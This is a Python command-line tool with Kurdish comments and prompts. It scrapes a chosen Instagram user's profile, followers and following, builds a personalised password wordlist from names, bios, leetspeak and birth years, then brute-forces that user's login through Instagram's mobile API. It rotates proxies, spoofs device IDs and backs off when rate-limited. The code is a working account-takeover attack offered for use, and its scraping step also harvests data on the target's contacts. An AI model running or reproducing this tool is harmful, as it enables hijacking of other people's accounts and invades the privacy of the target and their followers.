#!/usr/bin/env python3
"""
instagramlite — CLIـی interactive   (بەبێ instagrapi، تەنها requests)
  python instagramlite.py
"""

import getpass, json, os, random, re, sys, threading, time, unicodedata, uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from types import SimpleNamespace
from urllib.parse import quote, unquote

import requests

ROOT = Path("data")
ROOT.mkdir(exist_ok=True)
SESSION_FILE = ROOT / ".session"
MIN_LEN, MAX_LEN = 6, 30
CORE = ("123", "1234", "12345", "123456")

STOP = {"the","and","of","for","with","from","this","that","you","your","are",
        "insta","instagram","official","real","my","me","about","life",
        "love","follow","dm","link","bio","http","https","www","com","net"}
LEET = {"a":"4","e":"3","i":"1","o":"0","s":"5","t":"7","g":"9","b":"8"}
SUFFIX = ["", "123", "1234", "12345", "123456", "1", "12", "1234567", "0",
          "01", "07", "007", "69", "99", "111", "321", "!", "!!", "@", "_", "."]

UA_LIST = [
    # iPhone Safari — وەک ئەو براوزەرەی کوکییەکە لێی هاتووە
    ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 "
     "(KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1"),
    # Android Chrome
    ("Mozilla/5.0 (Linux; Android 13; SM-A013G) AppleWebKit/537.36 "
     "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"),
    # Windows Chrome
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
     "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"),
]
UA_APP = ("Instagram 269.0.0.18.75 Android (30/11; 320dpi; 720x1467; samsung; "
          "SM-A013G; a3core; qcom; en_US; 440353357")
UA_WEB = UA_LIST[0]
APP_ID = "936619743392459"
WEB = "https://www.instagram.com"
API = WEB + "/api/v1"

C = sys.stdout.isatty()
def cl(c, s): return f"\033[{c}m{s}\033[0m" if C else s
def ok(s):   print(cl("92", "  [✓] " + s))
def err(s):  print(cl("91", "  [x] " + s))
def warn(s): print(cl("93", "  [!] " + s))
def inf(s):  print(cl("96", "  [i] " + s))
def dim(s):  print(cl("90", "      " + s))
def line():  print(cl("90", "  " + "─" * 56))
def head(t):
    print()
    print(cl("1;36", "  " + t))
    line()


def ask(prompt, default=None):
    p = f"  {prompt}"
    if default:
        p += cl("90", f" [{default}]")
    p += ": "
    v = input(p).strip()
    if not v and default is not None:
        return default
    return v


def ask_pw(prompt="پاسس"):
    try:
        return getpass.getpass(f"  {prompt}: ")
    except Exception:
        return ask(prompt)


def ask_int(prompt, default):
    while True:
        v = ask(prompt, str(default))
        try:
            return int(v)
        except ValueError:
            err("ژمارە بنووسە")


def ask_yes(prompt, default="y"):
    return ask(prompt + " (y/n)", default).lower().startswith("y")


def tdir(t):
    d = ROOT / t.lower().lstrip("@")
    d.mkdir(parents=True, exist_ok=True)
    return d


def valid(pw):
    pw = unicodedata.normalize("NFKD", pw)
    pw = "".join(c for c in pw if ord(c) < 128)
    pw = re.sub(r"[^A-Za-z0-9._!@#$%&*\-]", "", pw)
    return pw if MIN_LEN <= len(pw) <= MAX_LEN else None


def tokens(txt, n=3):
    return [w.strip("._-") for w in re.split(r"[^0-9A-Za-z]+", txt or "")
            if len(w.strip("._-")) >= n and w.lower() not in STOP]


COOKIE_KEYS = ("sessionid", "ds_user_id", "csrftoken", "mid", "ig_did")


def parse_cookies(raw):
    """کوکی تەواو یان تەنها sessionid وەردەگرێت."""
    raw = (raw or "").strip()
    out = {}
    if ";" in raw or "sessionid=" in raw:
        for part in raw.replace("\n", ";").split(";"):
            if "=" in part:
                k, v = part.split("=", 1)
                k, v = k.strip(), v.strip().strip('"').strip("'")
                if k in COOKIE_KEYS and v:
                    out[k] = v
    elif raw:
        v = raw.strip('"').strip("'").split(";")[0]
        if v.lower().startswith("sessionid="):
            v = v.split("=", 1)[1]
        out["sessionid"] = v.strip()
    sid = out.get("sessionid", "")
    if sid and "%3A" not in sid and ":" in sid:
        sid = quote(sid, safe="")
    out["sessionid"] = sid
    return out


# =========================================================================== #
class IGError(Exception):
    pass


class IGAuthError(IGError):
    pass


class IG:
    """کلایەنتێکی بچووک بۆ private API بە کوکی یان پاسس."""

    def __init__(self, raw_cookie=None, proxy=None):
        self.proxy = proxy or os.environ.get("IG_PROXY") or None
        self.uid = None
        self.rank_token = None
        self.delay = (2, 6)
        self.cookies = parse_cookies(raw_cookie)
        self.sid = self.cookies.get("sessionid", "")

        # ds_user_id لە بەشی یەکەمی sessionid دەردەهێنرێت
        if self.sid and not self.cookies.get("ds_user_id"):
            pk = unquote(self.sid).split(":")[0]
            if pk.isdigit():
                self.cookies["ds_user_id"] = pk

        self.csrf = self.cookies.get("csrftoken") or "".join(
            random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=32))
        self.cookies["csrftoken"] = self.csrf

        self.s = requests.Session()
        self._cookies()
        self.s.headers.update({
            "User-Agent": UA_LIST[0],
            "X-IG-App-ID": APP_ID,
            "X-ASBD-ID": "129477",
            "X-IG-WWW-Claim": "0",
            "X-CSRFToken": self.csrf,
            "X-Requested-With": "XMLHttpRequest",
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Origin": WEB,
            "Referer": WEB + "/",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
        })

    def _cookies(self, sid=None):
        if sid:
            self.sid = sid
            self.cookies["sessionid"] = sid
        for c in list(self.s.cookies):
            self.s.cookies.clear(c.domain, c.path, c.name)
        for k, v in self.cookies.items():
            if v:
                self.s.cookies.set(k, v, domain=".instagram.com")

    def cookie_string(self):
        """کوکییەکانی ناو jar بۆ پاشەکەوتکردن."""
        pairs = {c.name: c.value for c in self.s.cookies if c.name in COOKIE_KEYS}
        return "; ".join(f"{k}={v}" for k, v in pairs.items())

    # ------------------------------------------------------------------ core --
    def _sleep(self):
        time.sleep(random.uniform(*self.delay))

    def _req(self, method, url, params=None, data=None, extra_headers=None, _retry=True):
        last = None
        for attempt in range(3):
            try:
                r = self.s.request(
                    method, url, params=params, data=data, headers=extra_headers,
                    timeout=30,
                    proxies=({"http": self.proxy, "https": self.proxy} if self.proxy else None),
                )
            except requests.RequestException as e:
                last = IGError(f"network: {type(e).__name__}")
                time.sleep(3 * (attempt + 1))
                continue

            body = r.text[:300]
            html = ("text/html" in r.headers.get("content-type", "")
                    or body.lstrip().startswith("<"))
            login_page = "/accounts/login" in r.url or "loginForm" in body

            if r.status_code in (401, 403) or '"login_required"' in body or html or login_page:
                if _retry and "%3A" in self.sid:
                    self._cookies(unquote(self.sid))
                    return self._req(method, url, params, data, extra_headers, _retry=False)
                if html or login_page:
                    raise IGAuthError("session قبووڵ نەکرا (لاپەڕەی لۆگین/HTML)")
                raise IGAuthError(f"session بەسەرچووە ({r.status_code})")

            if '"checkpoint_required"' in body:
                raise IGError("checkpoint — لە براوزەرەکەت پشتڕاستی بکەرەوە")
            if r.status_code == 429:
                last = IGError("rate limited (429)")
                time.sleep(30 * (attempt + 1))
                continue
            if r.status_code >= 400:
                last = IGError(f"HTTP {r.status_code}: {body[:120]}")
                time.sleep(2 * (attempt + 1))
                continue
            try:
                return r.json()
            except ValueError:
                raise IGError(f"وەڵامی نادروست: {body[:120]}")

        raise last or IGError("سەرکەوتوو نەبوو")

    def get(self, path, params=None):
        url = path if path.startswith("http") else API + path
        return self._req("GET", url, params)

    # ------------------------------------------------------------------ login --
    def _bootstrap(self):
        """csrftoken و mid لە سێرڤەر وەردەگرێت."""
        try:
            r = self.s.get(WEB + "/", timeout=30,
                           proxies=({"http": self.proxy, "https": self.proxy}
                                    if self.proxy else None))
        except requests.RequestException:
            return
        tok = self.s.cookies.get("csrftoken")
        if tok:
            self.csrf = tok
            self.cookies["csrftoken"] = tok
            self.s.headers["X-CSRFToken"] = tok

    def password_login(self, user, pw):
        """یوسەرنەیم یان ئیمەیل + پاسس. (OK | 2FA | CHALLENGE | BAD | UNKNOWN)"""
        self._bootstrap()
        payload = {
            "username": user,
            "enc_password": f"#PWD_INSTAGRAM_BROWSER:0:{int(time.time())}:{pw}",
            "queryParams": "{}",
            "optIntoOneTap": "false",
            "stopDeletionNonce": "",
            "trustedDeviceRecords": "{}",
        }
        hdr = {
            "X-Instagram-AJAX": "1",
            "X-CSRFToken": self.csrf,
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": WEB + "/",
            "Origin": WEB,
        }
        for url in (API + "/web/accounts/login/ajax/", API + "/web/accounts/login/"):
            j = self._req("POST", url, data=payload, extra_headers=hdr)
            if not isinstance(j, dict):
                continue

            info = j.get("two_factor_info") or {}
            if j.get("two_factor_required"):
                ident = info.get("two_factor_identifier") or j.get("two_factor_identifier")
                return "2FA", ident

            if j.get("authenticated") or j.get("user") is True:
                return "OK", None

            if j.get("challenge_required") or "challenge" in j:
                ch = j.get("challenge") or {}
                return "CHALLENGE", ch.get("url") or j.get("checkpoint_url")

            msg = (j.get("message") or "").lower()
            if j.get("invalid_credentials") or "password" in msg or "username" in msg:
                return "BAD", j.get("message")

            if j.get("checkpoint_url"):
                return "CHALLENGE", j["checkpoint_url"]

            return "UNKNOWN", j.get("message")

        raise IGError("وەڵامی نەناسراو لە سێرڤەر")

    def submit_2fa(self, user, ident, code):
        hdr = {
            "X-Instagram-AJAX": "1",
            "X-CSRFToken": self.csrf,
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": WEB + "/",
            "Origin": WEB,
        }
        data = {"username": user, "verificationCode": code,
                "identifier": ident, "queryParams": "{}"}
        for url in (API + "/web/accounts/login/ajax/two_factor/",
                    API + "/web/accounts/login/two_factor/"):
            try:
                j = self._req("POST", url, data=data, extra_headers=hdr)
            except IGError:
                continue
            if isinstance(j, dict) and j.get("authenticated"):
                return True
        return False

    # ------------------------------------------------------------- endpoints --
    def check_session(self):
        """بە سێ UA هەوڵ دەدات؛ session پشتڕاست دەکاتەوە."""
        errs = []
        for ua in UA_LIST:
            self.s.headers["User-Agent"] = ua
            try:
                u = self.get("/accounts/current_user/", {"edit": "true"})["user"]
            except IGError as e:
                errs.append(str(e))
                uid = self.cookies.get("ds_user_id")
                if not uid:
                    continue
                try:
                    u = self.get(f"/users/{uid}/info/")["user"]
                except IGError as e2:
                    errs.append(str(e2))
                    continue
            self.uid = u["pk"]
            self.rank_token = f"{u['pk']}_{uuid.uuid4()}"
            return SimpleNamespace(**u)
        raise IGAuthError(" / ".join(dict.fromkeys(errs))[:280])

    def user_id_from_username(self, username):
        username = username.lstrip("@")
        try:
            j = self.get(f"{WEB}/api/v1/users/web_profile_info/", {"username": username})
            uid = (j.get("data") or {}).get("user", {}).get("id")
            if uid:
                return str(uid)
        except IGError:
            pass
        return str(self.get(f"/users/{username}/usernameinfo/")["user"]["pk"])

    def user_info(self, uid):
        return SimpleNamespace(**self.get(f"/users/{uid}/info/")["user"])

    def page(self, uid, kind, max_id=None):
        params = {"count": 200, "rank_token": self.rank_token or str(uuid.uuid4()),
                  "search_query": ""}
        if max_id:
            params["max_id"] = max_id
        return self.get(f"/friendships/{uid}/{kind}/", params)


# =========================================================================== #
class App:
    def __init__(self):
        self.cl = None
        self.target = None
        self.uid = None

    # ---------------------------------------------------------------- login --
    def login(self):
        head("لۆگین")

        # ١) sessionـی پاشەکەوتکراو
        if SESSION_FILE.exists():
            old = SESSION_FILE.read_text().strip()
            dim("sessionـێکی پاشەکەوتکراو هەیە: " + old[:24] + "...")
            if ask_yes("بیبەکاربهێنمەوە؟"):
                return self._login_cookie(old)

        # ٢) شێواز
        print()
        print("    " + cl("96", "1") + "  یوسەرنەیم / ئیمەیل + پاسس")
        print("    " + cl("96", "2") + "  کوکی sessionid")
        print()
        mode = ask("شێواز", "1")

        if mode == "2":
            print()
            dim("F12 → Application → Cookies → https://www.instagram.com")
            dim("باشتر هەموو کوکییەکان بە یەک کاتدا کۆپی بکە")
            print()
            ck = ask("کوکی")
            if not ck:
                err("sessionid پێویستە")
                return False
            return self._login_cookie(ck)

        return self._login_password()

    def _login_password(self):
        user = ask("یوسەرنەیم یان ئیمەیل")
        if not user:
            err("پێویستە")
            return False
        pw = ask_pw()
        if not pw:
            err("پاسس پێویستە")
            return False

        self.cl = IG()
        dim("چاوەڕوان بە...")
        try:
            res, extra = self.cl.password_login(user, pw)
        except IGError as e:
            err(f"لۆگین سەرنەکەوت: {e}")
            return False

        if res == "BAD":
            err(f"یوسەرنەیم یان پاسس هەڵەیە ({extra})")
            return False
        if res == "CHALLENGE":
            warn("ئینستاگرام پشتڕاستکردنەوەی پێویستە (challenge)")
            if extra:
                dim(str(extra))
            dim("لە ئەپ یان براوزەر پشتڕاستی بکەرەوە، پاشان دووبارە لۆگین بکە")
            return False
        if res == "2FA":
            code = ask("کۆدی 2FA")
            if not code:
                err("کۆد پێویستە")
                return False
            if not self.cl.submit_2fa(user, extra, code):
                err("کۆدەکە دروست نەبوو")
                return False
        elif res != "OK":
            err(f"وەڵامی نەناسراو: {extra}")
            return False

        return self._finish_login()

    def _login_cookie(self, ck):
        try:
            self.cl = IG(ck)
            return self._finish_login()
        except IGError as e:
            err(f"لۆگین سەرنەکەوت: {e}")
            if SESSION_FILE.exists():
                SESSION_FILE.unlink()
                dim("sessionـە پاشەکەوتکراوەکە سڕایەوە")
            return False

    def _finish_login(self):
        try:
            me = self.cl.check_session()
        except IGAuthError as e:
            err(f"session قبووڵ نەکرا: {e}")
            return False
        except IGError as e:
            err(f"پشکنین سەرنەکەوت: {e}")
            return False

        cs = self.cl.cookie_string()
        if "sessionid=" in cs:
            SESSION_FILE.write_text(cs)
            try:
                os.chmod(SESSION_FILE, 0o600)
            except OSError:
                pass
        ok(f"لۆگین وەک @{me.username} ({me.follower_count} follower)")
        return True

    # ----------------------------------------------------------------- dump --
    def paginate(self, uid, kind):
        users, max_id = {}, None
        while True:
            res = self.cl.page(uid, kind, max_id)
            batch = res.get("users") or []
            for u in batch:
                users[str(u["pk"])] = u
            print(cl("90", f"\r      {kind}: {len(users)} ..."), end="", flush=True)
            max_id = res.get("next_max_id")
            if not max_id or not batch:
                break
            time.sleep(random.uniform(3, 7))
        print("\r" + " " * 50 + "\r", end="")
        return users

    def do_dump(self):
        head("dump")
        name = ask("usernameـی target")
        if not name:
            return
        try:
            uid = self.cl.user_id_from_username(name)
        except IGError as e:
            err(f"target نەدۆزرایەوە ({e})")
            return

        try:
            info = self.cl.user_info(uid)
        except IGError as e:
            err(f"زانیاری نەهات ({e})")
            return

        print()
        print(f"    @{info.username}")
        print(f"    ناو: {info.full_name or '—'}")
        print(f"    follower: {info.follower_count}   following: {info.following_count}")
        print(f"    private: {'بەڵێ' if info.is_private else 'نەخێر'}")
        if info.biography:
            dim(info.biography.replace("\n", " ")[:90])
        print()

        if info.is_private and not info.followed_by_viewer:
            warn("ئەم ئەکاونتە privateـە و تۆ followerـی نیت — dump بەتاڵ دەبێتەوە")
        if not ask_yes("دەست بە dump بکەم؟"):
            return

        self.target, self.uid = info.username, uid
        d = tdir(self.target)
        (d / "profile.json").write_text(json.dumps({
            "pk": uid, "username": info.username, "full_name": info.full_name,
            "biography": info.biography, "external_url": info.external_url,
            "is_private": info.is_private, "follower_count": info.follower_count,
            "following_count": info.following_count,
        }, ensure_ascii=False, indent=2))

        try:
            print(cl("90", "      follower دەکێشرێت..."))
            fw = self.paginate(uid, "followers")
            ok(f"followers: {len(fw)}")
            time.sleep(random.uniform(20, 35))
            print(cl("90", "      following دەکێشرێت..."))
            fg = self.paginate(uid, "following")
            ok(f"following: {len(fg)}")
        except KeyboardInterrupt:
            err("dump پچڕا")
            return
        except IGError as e:
            err(f"dump شکا: {e}")
            return

        def save(users, n):
            rows = [{"pk": k, "username": u.get("username"),
                     "full_name": u.get("full_name"),
                     "is_private": u.get("is_private")} for k, u in users.items()]
            (d / f"{n}.json").write_text(json.dumps(rows, ensure_ascii=False, indent=2))
            (d / f"{n}.txt").write_text("\n".join(r["username"] or "" for r in rows))

        save(fw, "followers")
        save(fg, "following")
        mutual = set(fw) & set(fg)
        (d / "mutual.json").write_text(json.dumps(
            [{"pk": k, "username": fw[k].get("username"),
              "full_name": fw[k].get("full_name")} for k in mutual],
            ensure_ascii=False, indent=2))
        ok(f"mutual: {len(mutual)}")
        ok(f"پاشەکەوتکرا لە {d}")

        if ask_yes("ئێستا wordlist دروست بکەم؟"):
            self.do_wordlist()

    # -------------------------------------------------------------- wordlist --
    def build(self, relations=400, extra=None, years=(1985, 2008), known=None, top=None):
        d = tdir(self.target)
        prof = json.loads((d / "profile.json").read_text())
        scored = []

        for w in tokens(prof["username"]):
            scored.append((100, w))
        for w in tokens(prof["full_name"]):
            scored.append((95, w))
        for w in tokens(prof["biography"], 4):
            scored.append((70, w))
        for w in tokens(prof.get("external_url") or "", 4):
            scored.append((55, w))

        if (d / "mutual.json").exists():
            for u in json.loads((d / "mutual.json").read_text())[:relations]:
                for w in tokens(u.get("full_name") or ""):
                    scored.append((85, w))
                if u.get("username"):
                    scored.append((80, u["username"].strip("._")))

        for f, sc in (("following", 60), ("followers", 50)):
            p = d / f"{f}.json"
            if p.exists():
                for u in json.loads(p.read_text())[:relations]:
                    for w in tokens(u.get("full_name") or ""):
                        scored.append((sc, w))
                    if u.get("username"):
                        scored.append((sc - 10, u["username"].strip("._")))

        for e in extra or []:
            if Path(e).exists():
                for l in Path(e).read_text().splitlines():
                    if l.strip():
                        scored.append((90, l.strip()))

        gen = {}
        def add(pw, s):
            p = valid(pw)
            if p and gen.get(p, -1) < s:
                gen[p] = s

        for s, t in scored:
            if s < 70:
                continue
            for suf in CORE:
                add(t + suf, s + 20)
                add(t.lower() + suf, s + 20)
                add(t.capitalize() + suf, s + 19)
                add(t.upper() + suf, s + 18)

        parts = [w for s, w in scored if s >= 90][:6]

        for s, t in scored:
            base = [t, t.lower(), t.capitalize(), t.upper()]
            if "_" in t or "." in t:
                base += [t.replace("_", ""), t.replace(".", ""),
                         t.replace("_", "."), t.replace(".", "_")]
            for b in base:
                add(b, s)
                for suf in SUFFIX:
                    add(b + suf, s - 5)
            low = t.lower()
            add("".join(LEET.get(c, c) for c in low), s - 8)
            for suf in ("1", "123", "!"):
                add("".join(LEET.get(c, c) for c in low) + suf, s - 8)

        yrs = [str(y) for y in range(years[0], years[1] + 1)]
        for i, p1 in enumerate(parts):
            for p2 in parts[i + 1:]:
                for sep in ("", "_", ".", "-"):
                    add(f"{p1}{sep}{p2}", 88)
                    add(f"{p2}{sep}{p1}", 86)
                for y in yrs:
                    add(f"{p1}{p2}{y}", 84)
            for y in yrs:
                add(f"{p1}{y}", 82)

        kn = set()
        for k in known or []:
            kp = Path(k)
            for f in ([kp] if kp.is_file() else list(kp.rglob("*.txt"))):
                try:
                    kn.update(x.strip() for x in f.read_text(errors="ignore").splitlines() if x.strip())
                except OSError:
                    pass

        items = [(p, s) for p, s in gen.items() if p not in kn]
        items.sort(key=lambda kv: (-kv[1], kv[0]))
        return (items[:top] if top else items), len(kn)

    def do_wordlist(self):
        if not self.target:
            err("سەرەتا dump بکە")
            return
        head("wordlist")
        rel = ask_int("چەند هاوڕێ/فۆڵۆوەر بخوێنرێتەوە", 400)
        yf = ask_int("ساڵی لەدایکبوون لە", 1985)
        yt = ask_int("بۆ", 2008)
        extra = []
        e = ask("فایلی زانیاری کەسی (ئارەزوومەندانە)", "")
        if e:
            extra.append(e)
        known = []
        k = ask("فایل/بوخچەی ووشەی پێشتر دۆزراوە (ئارەزوومەندانە)", "")
        if k:
            known.append(k)

        items, nk = self.build(rel, extra, (yf, yt), known)
        if nk:
            dim(f"{nk} ووشەی ناسراو لابرا")
        if not items:
            err("هیچ پاڵێوراوێک دروست نەبوو")
            return

        print()
        print(f"    {len(items)} پاڵێوراو. ٣٠ـی سەرەتا:")
        print()
        for pw, s in items[:30]:
            print(f"    {cl('90', f'{s:4d}')}  {pw}")
        print()

        out = tdir(self.target) / "wordlist.txt"
        out.write_text("\n".join(p for p, _ in items))
        ok(f"نووسرا لە {out}")

        if ask_yes("ئێستا کراک بکەم؟"):
            self.do_attack()

    # ---------------------------------------------------------------- attack --
    def try_login(self, pw, proxy, device, guid):
        s = requests.Session()
        s.headers.update({
            "User-Agent": UA_APP, "X-IG-App-ID": APP_ID,
            "X-IG-Capabilities": "3brTvx0=", "X-IG-Connection-Type": "WIFI",
            "Accept-Language": "en-US",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        })
        if proxy:
            s.proxies = {"http": proxy, "https": proxy}
        r = s.post("https://i.instagram.com/api/v1/accounts/login/", timeout=30, data={
            "username": self.target,
            "enc_password": f"#PWD_INSTAGRAM_BROWSER:0:{int(time.time())}:{pw}",
            "device_id": device, "guid": guid, "login_attempt_count": 0,
        })
        b = r.text
        if "logged_in_user" in b or '"user": true' in b:
            return "OK"
        if "two_factor_required" in b:
            return "2FA"
        if "challenge_required" in b:
            return "CHALLENGE"
        if "bad_password" in b or "incorrect" in b:
            return "BAD"
        if r.status_code == 429:
            return "RATE"
        return "UNKNOWN"

    def do_attack(self):
        if not self.target:
            err("سەرەتا target دیاری بکە")
            return
        d = tdir(self.target)
        if not (d / "wordlist.txt").exists():
            err("wordlist.txt نییە — سەرەتا wordlist دروست بکە")
            return

        head("کراک")
        delay = float(ask("delay لە نێوان هەوڵەکان (چرکە)", "4"))
        threads = ask_int("threads", 1)
        plist = []
        pf = ask("فایلی proxy (ئارەزوومەندانە)", "")
        if pf and Path(pf).exists():
            plist = [x.strip() for x in Path(pf).read_text().splitlines() if x.strip()]
            random.shuffle(plist)
            ok(f"{len(plist)} proxy بارکرا")

        tried_file = d / "tried.txt"
        tried = set(tried_file.read_text().splitlines()) if tried_file.exists() else set()
        pws = [p for p in (d / "wordlist.txt").read_text().splitlines()
               if p and p not in tried]
        if not pws:
            ok("هەموو ووشەکان پێشتر تاقیکراونەتەوە")
            return

        print()
        print(f"    {len(pws)} ووشە لە خشتەدا ({len(tried)} پێشتر تاقیکراوە)")
        print("    ٢٠ـی سەرەتا:")
        for p in pws[:20]:
            print(cl("90", "      " + p))
        print()
        if not ask_yes("دەست پێ بکەم؟"):
            return

        lock, found, n = threading.Lock(), [], {"i": 0}

        def worker(pw):
            if found:
                return
            dev, guid = "android-" + uuid.uuid4().hex[:16], str(uuid.uuid4())
            res = "ERR"
            for _ in range(3):
                try:
                    res = self.try_login(pw, plist.pop(0) if plist else None, dev, guid)
                    break
                except Exception:
                    time.sleep(5)
            with lock:
                with open(tried_file, "a") as f:
                    f.write(pw + "\n")
                n["i"] += 1
                i = n["i"]
            mark = {"OK": cl("92", "✓"), "2FA": cl("93", "🔑"),
                    "CHALLENGE": cl("93", "!"), "BAD": " "}.get(res, "?")
            print(f"    {mark} [{i}] {pw} {cl('90', res)}")
            if res in ("OK", "2FA"):
                found.append(pw)
                (d / "found.txt").write_text(f"{self.target}:{pw} ({res})\n")
                print()
                print(cl("1;92", f"    ★ دۆزرایەوە: {pw}   ({res})"))
                print()
            if res in ("CHALLENGE", "RATE"):
                warn("وەستان بۆ ٩٠ چرکە")
                time.sleep(90)

        try:
            with ThreadPoolExecutor(max_workers=threads) as ex:
                for pw in pws:
                    ex.submit(worker, pw)
                    time.sleep(delay + random.uniform(0, 2))
        except KeyboardInterrupt:
            err("کراک پچڕا — بە 'resume' دەتوانیت بەردەوام بیت")
            return

        if found:
            ok(f"ووشەی نهێنی: {found[0]}")
        else:
            warn("هیچ نەگیرا — proxy یان wordlist باشتر بکە")

    # ---------------------------------------------------------------- misc --
    def results(self):
        head("ئەنجامەکان")
        ds = [x for x in ROOT.iterdir() if x.is_dir() and not x.name.startswith(".")]
        if not ds:
            dim("هیچ داتایەک نییە")
            return
        for x in ds:
            f = x / "found.txt"
            status = cl("92", f.read_text().strip()) if f.exists() else cl("90", "—")
            cnt = len((x / "wordlist.txt").read_text().splitlines()) if (x / "wordlist.txt").exists() else 0
            print(f"    {x.name:24} wordlist:{cnt:<6} {status}")

    def menu(self):
        while True:
            print()
            line()
            t = cl("1;97", f" target: @{self.target}") if self.target else cl("90", " target: —")
            print(t)
            line()
            print("    " + cl("96", "1") + "  dump (follower + following)")
            print("    " + cl("96", "2") + "  دروستکردنی wordlist")
            print("    " + cl("96", "3") + "  کراک")
            print("    " + cl("96", "4") + "  هەموو بە خۆکاری")
            print("    " + cl("96", "5") + "  ئەنجامەکان")
            print("    " + cl("96", "6") + "  گۆڕینی هەژمار")
            print("    " + cl("96", "0") + "  دەرچوون")
            print()
            c = ask("هەڵبژاردە")
            try:
                if c == "1": self.do_dump()
                elif c == "2": self.do_wordlist()
                elif c == "3": self.do_attack()
                elif c == "4":
                    self.do_dump()
                    if self.target: self.do_wordlist()
                elif c == "5": self.results()
                elif c == "6":
                    self.login()
                elif c in ("0", "q"):
                    print()
                    dim("خوا حافیز")
                    return
                else:
                    warn("هەڵبژاردەی نادروست")
            except KeyboardInterrupt:
                print()
                warn("گەڕایەوە بۆ menu")


def main():
    print()
    print(cl("1;95", "  instagramlite"))
    print(cl("90", "  follower dump · wordlist · crack"))

    app = App()
    if not app.login():
        sys.exit(1)
    app.menu()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n  کۆتایی")